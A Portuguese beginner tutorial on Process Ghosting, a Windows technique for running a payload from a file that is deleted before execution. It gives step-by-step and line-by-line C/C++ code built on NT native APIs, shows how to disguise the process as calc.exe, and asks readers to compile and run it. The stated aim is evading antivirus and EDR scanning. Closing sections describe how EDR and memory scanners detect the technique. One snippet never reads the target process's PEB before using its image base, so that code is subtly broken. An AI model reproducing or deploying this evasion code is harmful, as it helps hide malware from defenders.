# 📘 5.6 — Process Ghosting: Criando Processos a Partir de Arquivos Excluídos — Nível Iniciante

> **Objetivo:** Entender o que é Process Ghosting, como funciona o "truque da exclusão pendente", como criar um processo a partir de um arquivo que já não existe no disco, e como o Windows mantém a imagem viva na memória através de uma seção `SEC_IMAGE`. Escrito para quem nunca ouviu falar de Process Ghosting, de `NtSetInformationFile` ou de seção de imagem.

---

## 🧩 1. O Conceito (com suas palavras)

O **Process Ghosting** é uma técnica de **injeção de processos** que cria e executa um processo a partir de um **arquivo que já não existe no disco** no momento da execução do processo. O código malicioso **nunca** está em um estado aberto e acessível no disco: ele é **gravado** enquanto o arquivo está **marcado para exclusão**, o arquivo é **removido**, e o processo **continua a ser executado** a partir de uma **seção na memória**.

**Por que isso é importante?**
Porque, entre a gravação do arquivo e a execução do processo, existe uma **janela muito estreita** em que o arquivo poderia ser escaneado por um antivírus. Além disso, o **flag de exclusão pendente** impede que outros processos **abram** o arquivo (a maioria das tentativas retorna `STATUS_DELETE_PENDING`). Quando o arquivo é **excluído** do disco, o antivírus **não tem mais nada para verificar**.

**Analogia:** Imagine que você escreve uma carta, **marca para queimar** (exclusão pendente), e **tira uma foto** (a seção `SEC_IMAGE`) antes de queimar. Você queima a carta (o arquivo é excluído). Mas a foto (a memória) ainda tem a carta. Quem procurar a carta no disco não encontra nada. Mas a carta ainda está viva na foto.

---

## 🧠 2. A Lógica: Como o Process Ghosting Funciona (Passo a Passo)

### 2.1 O Truque da Exclusão Pendente

A exclusão de arquivos no Windows **não apaga** um arquivo imediatamente ao ser solicitada. A exclusão é feita em etapas:

1. O arquivo é **marcado como "exclusão pendente"** ao chamar `NtSetInformationFile` com `FileDispositionInformation`.
2. O arquivo **só é realmente excluído** quando **todos os seus handles abertos** são fechados.
3. Enquanto a exclusão estiver pendente, o arquivo **não poderá ser aberto** por outros processos (a maioria das tentativas retorna `STATUS_DELETE_PENDING`).

**A descoberta fundamental:** o Windows permite a criação de uma **seção de imagem (`SEC_IMAGE`)** a partir de um arquivo com **exclusão pendente**. Uma vez criado o objeto de seção, ele mantém sua **própria referência de kernel** ao conteúdo do arquivo. Mesmo após o fechamento do handle do arquivo e a **exclusão física** do arquivo do disco, o objeto de seção **persiste na memória** com o conteúdo do arquivo intacto. Um processo pode então ser criado a partir dessa seção.

### 2.2 Comparação com Técnicas Relacionadas

| Técnica | Método | Arquivo no disco | Status |
| :--- | :--- | :--- | :--- |
| **Process Hollowing** | Sobrescrever a memória de um processo suspenso | Processo legítimo visível | Amplamente detectado. |
| **Process Doppelgänging (2017)** | Transações NTFS (TxF) — reversão após a criação da seção | Arquivo nunca confirmado | TxF obsoleto, mitigado. |
| **Process Ghosting (2021)** | Flag de exclusão pendente antes da criação da seção | Excluído antes da execução do processo | Detectável, mas com menos assinatura. |
| **Process Herpaderping** | Seção criada antes da modificação do arquivo | O arquivo modificado permanece no disco | Variante. |

O **Process Doppelgänging** e o **Process Ghosting** compartilham o mesmo objetivo (processar a partir de um arquivo que os scanners não conseguem inspecionar), mas usam **mecanismos diferentes** do sistema operacional. O **Ghosting** é mais **simples** porque não requer a API TxF (Transactional NTFS), que está **obsoleta** e com uso restrito.

### 2.3 Os 6 Passos do Process Ghosting

**Passo 1 — Criar um arquivo temporário:**
```c
wchar_t dummy_name[MAX_PATH] = {};
wchar_t temp_path[MAX_PATH] = {};
GetTempPathW(MAX_PATH, temp_path);
GetTempFileNameW(temp_path, L"TH", 0, dummy_name);

NTSTATUS stat = NtOpenFile(&file,
    DELETE | SYNCHRONIZE | GENERIC_READ | GENERIC_WRITE,
    &attr,
    &status_block,
    FILE_SHARE_READ | FILE_SHARE_WRITE,
    FILE_SUPERSEDE | FILE_SYNCHRONOUS_IO_NONALERT
);
```
O direito de acesso crítico é `DELETE` (necessário para a etapa de descarte). `FILE_SUPERSEDE` cria o arquivo ou o sobrescreve se ele já existir.

**Passo 2 — Marcar para exclusão:**
```c
FILE_DISPOSITION_INFORMATION info = {};
info.DeleteFile = TRUE;

NtSetInformationFile(hDelFile, &status_block, &info, sizeof(info), FileDispositionInformation);
```
Após essa chamada, o arquivo fica **pendente de exclusão**. Qualquer tentativa de outro processo de abrir o arquivo **falhará** com `STATUS_DELETE_PENDING`. Essa é a **principal propriedade de evasão**: um antivírus/EDR que tenta verificar o arquivo no momento do carregamento **não consegue abri-lo**.

**Passo 3 — Escrever a payload:**
```c
LARGE_INTEGER ByteOffset = {};
NtWriteFile(hDelFile, NULL, NULL, NULL, &status_block,
    payloadBuf, payloadSize, &ByteOffset, NULL);
```
Apesar da flag de exclusão pendente, o handle que definiu a flag **ainda pode escrever** no arquivo. A payload (um executável PE válido) é gravada nos dados do arquivo. O arquivo agora contém os **bytes da payload**, mas permanece **inacessível** a outros abridores.

**Passo 4 — Criar a seção de imagem (etapa fundamental):**
```c
HANDLE hSection = nullptr;
NtCreateSection(&hSection,
    SECTION_ALL_ACCESS,
    NULL,
    0,
    PAGE_READONLY,
    SEC_IMAGE,
    hDelFile
);
```
`SEC_IMAGE` indica ao kernel que **trate o arquivo como uma imagem PE**: analisar os cabeçalhos, configurar os mapeamentos de seção e aplicar as realocações. O kernel cria um **objeto de seção** e mantém sua **própria referência** ao conteúdo do arquivo.

**Esta é a chamada crucial.** O objeto de seção agora contém o conteúdo do arquivo de forma **independente**. Não importa o que aconteça com o arquivo a partir deste ponto.

**Passo 5 — Fechar o handle do arquivo → arquivo excluído:**
```c
NtClose(hDelFile);
hDelFile = nullptr;
```
O fechamento do último handle para o arquivo com exclusão pendente faz com que o sistema operacional **conclua a exclusão**. O arquivo é **removido do diretório**. O arquivo temporário **desaparece**. O objeto de seção **permanece** porque o kernel mantém uma referência separada.

**Neste ponto:** não há arquivo no disco, mas existe uma seção `SEC_IMAGE` válida na memória contendo a payload.

**Passo 6 — Criar processo, configurar e iniciar thread:**
```c
HANDLE hProcess = nullptr;
NtCreateProcessEx(&hProcess,
    PROCESS_ALL_ACCESS,
    NULL,
    NtCurrentProcess(),
    PS_INHERIT_HANDLES,
    hSection,
    NULL, NULL, FALSE
);
```
`NtCreateProcessEx` com um **handle de seção** cria um processo **diretamente da seção** sem especificar nenhum caminho de arquivo. O processo existe e está mapeado, mas seu arquivo de imagem **desapareceu**.

Em seguida, para configurar a execução:
```c
PROCESS_BASIC_INFORMATION pi = {};
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pi, sizeof(pi), &ReturnLength);
PEB peb_copy = {};
ULONGLONG imageBase = (ULONGLONG)peb_copy.ImageBaseAddress;

DWORD payload_ep = get_entry_point_rva(payloadBuf);
ULONGLONG procEntry = payload_ep + imageBase;

setup_process_parameters(hProcess, pi, targetPath);

HANDLE hThread = nullptr;
NtCreateThreadEx(&hThread,
    THREAD_SET_INFORMATION,
    NULL,
    hProcess,
    (LPTHREAD_START_ROUTINE)procEntry,
    NULL, FALSE, 0, 0, 0, NULL
);
```
O `targetPath` é o **caminho que aparece nas listagens de processos** — não o executável em si. O código o define para um caminho de processo legítimo (ex: `calc.exe`) para **disfarçar** o processo.

### 2.4 Como o Processo se Apresenta às Ferramentas

**Gerenciador de Tarefas / Process Explorer:**
- O **PID** está visível.
- O **nome do processo** é o que `targetPath` especificou (ex: `calc.exe`).
- O **caminho real da imagem** é vazio ou resolve para um arquivo **inexistente**.
- CPU/memória: normal.

**Process Monitor (ProcMon):**
- **Nenhum** evento de abertura de arquivo para o caminho "legítimo".
- Os eventos de criação/gravação/exclusão de arquivos temporários aparecem.
- **Não foi possível** resolver o caminho da imagem para o processo fantasma.

**PE-Sieve (scanner de memória):**
- Encontra o processo.
- É possível analisar a **imagem na memória** independentemente de o arquivo existir ou não.
- Se a payload tiver assinaturas conhecidas, o PE-Sieve a detecta na memória.

---

## 💻 3. O Código: Process Ghosting (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
// Passo 1: Criar o arquivo temporário
wchar_t temp_path[MAX_PATH] = {};
GetTempPathW(MAX_PATH, temp_path);
wchar_t dummy_name[MAX_PATH] = {};
GetTempFileNameW(temp_path, L"TH", 0, dummy_name);

HANDLE hDelFile = NULL;
OBJECT_ATTRIBUTES attr = { sizeof(attr) };
UNICODE_STRING uniName;
RtlInitUnicodeString(&uniName, dummy_name);
InitializeObjectAttributes(&attr, &uniName, OBJ_CASE_INSENSITIVE, NULL, NULL);

IO_STATUS_BLOCK status_block = {};
NTSTATUS stat = NtOpenFile(&hDelFile,
    DELETE | SYNCHRONIZE | GENERIC_READ | GENERIC_WRITE,
    &attr,
    &status_block,
    FILE_SHARE_READ | FILE_SHARE_WRITE,
    FILE_SUPERSEDE | FILE_SYNCHRONOUS_IO_NONALERT
);

// Passo 2: Marcar para exclusão
FILE_DISPOSITION_INFORMATION info = {};
info.DeleteFile = TRUE;
NtSetInformationFile(hDelFile, &status_block, &info, sizeof(info), FileDispositionInformation);

// Passo 3: Escrever a payload
LARGE_INTEGER ByteOffset = {};
NtWriteFile(hDelFile, NULL, NULL, NULL, &status_block,
    payloadBuf, payloadSize, &ByteOffset, NULL);

// Passo 4: Criar a seção de imagem
HANDLE hSection = NULL;
NtCreateSection(&hSection,
    SECTION_ALL_ACCESS,
    NULL,
    0,
    PAGE_READONLY,
    SEC_IMAGE,
    hDelFile
);

// Passo 5: Fechar o handle do arquivo (o arquivo é excluído)
NtClose(hDelFile);

// Passo 6: Criar o processo a partir da seção
HANDLE hProcess = NULL;
NtCreateProcessEx(&hProcess,
    PROCESS_ALL_ACCESS,
    NULL,
    NtCurrentProcess(),
    PS_INHERIT_HANDLES,
    hSection,
    NULL, NULL, FALSE
);

// (Configurar o PEB, o entry point, e criar a thread)
```

**O que cada linha faz:**
- `GetTempPathW` / `GetTempFileNameW` → gera um nome de arquivo temporário.
- `NtOpenFile` → abre o arquivo com acesso `DELETE`.
- `NtSetInformationFile(..., FileDispositionInformation)` → marca o arquivo para exclusão pendente.
- `NtWriteFile` → escreve a payload no arquivo.
- `NtCreateSection(..., SEC_IMAGE, hDelFile)` → cria a seção de imagem a partir do arquivo.
- `NtClose(hDelFile)` → fecha o handle do arquivo (o arquivo é excluído).
- `NtCreateProcessEx(..., hSection, ...)` → cria o processo a partir da seção.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, linkando `ntdll.lib`).
2. **Rode** o programa. Ele deve criar o processo (ex: `calc.exe`).
3. **Abra o Process Explorer** e veja o processo. O **caminho da imagem** deve ser vazio ou inexistente.
4. **Verifique o disco** (pasta `%TEMP%`): o arquivo temporário **não** deve existir (foi excluído).
5. **Conclusão:** Se o processo está rodando, mas o arquivo da imagem não existe no disco, você **entendeu** o Process Ghosting.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O `NtCreateSection` falha:** verifique se o handle do arquivo está com acesso `DELETE` e se o arquivo está com exclusão pendente.
- **O processo não é criado:** verifique se o `NtCreateProcessEx` recebeu o handle da seção correto.
- **O EDR vê:** a sequência `NtSetInformationFile(FileDispositionInformation)` → `NtWriteFile` → `NtCreateSection(SEC_IMAGE)` no mesmo handle é **extremamente incomum** em softwares legítimos. O uso de `NtCreateProcessEx` com um **handle de seção** (em vez de um caminho de arquivo de imagem) também é **raro e detectável**. O **ETW-TI** captura dados de `NtCreateProcessEx` com o argumento de seção. Qualquer EDR que verifique se a **imagem mapeada de um processo possui um arquivo correspondente no disco** sinalizará esse processo imediatamente. O **CrowdStrike**, o **Microsoft Defender for Endpoint** e outros EDRs de nível 1 adicionaram detecção para Process Ghosting logo após a divulgação pública (2021-2022).

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Process Doppelgänging:** estude a técnica que usa transações NTFS (TxF) (mais antiga, obsoleta).
- **Process Herpaderping:** estude a variante que modifica o arquivo depois de criar a seção.
- **Process Hollowing:** estude a técnica clássica de sobrescrever a memória de um processo suspenso.
- **PE-Sieve / Moneta:** estude como essas ferramentas detectam processos fantasma na memória.
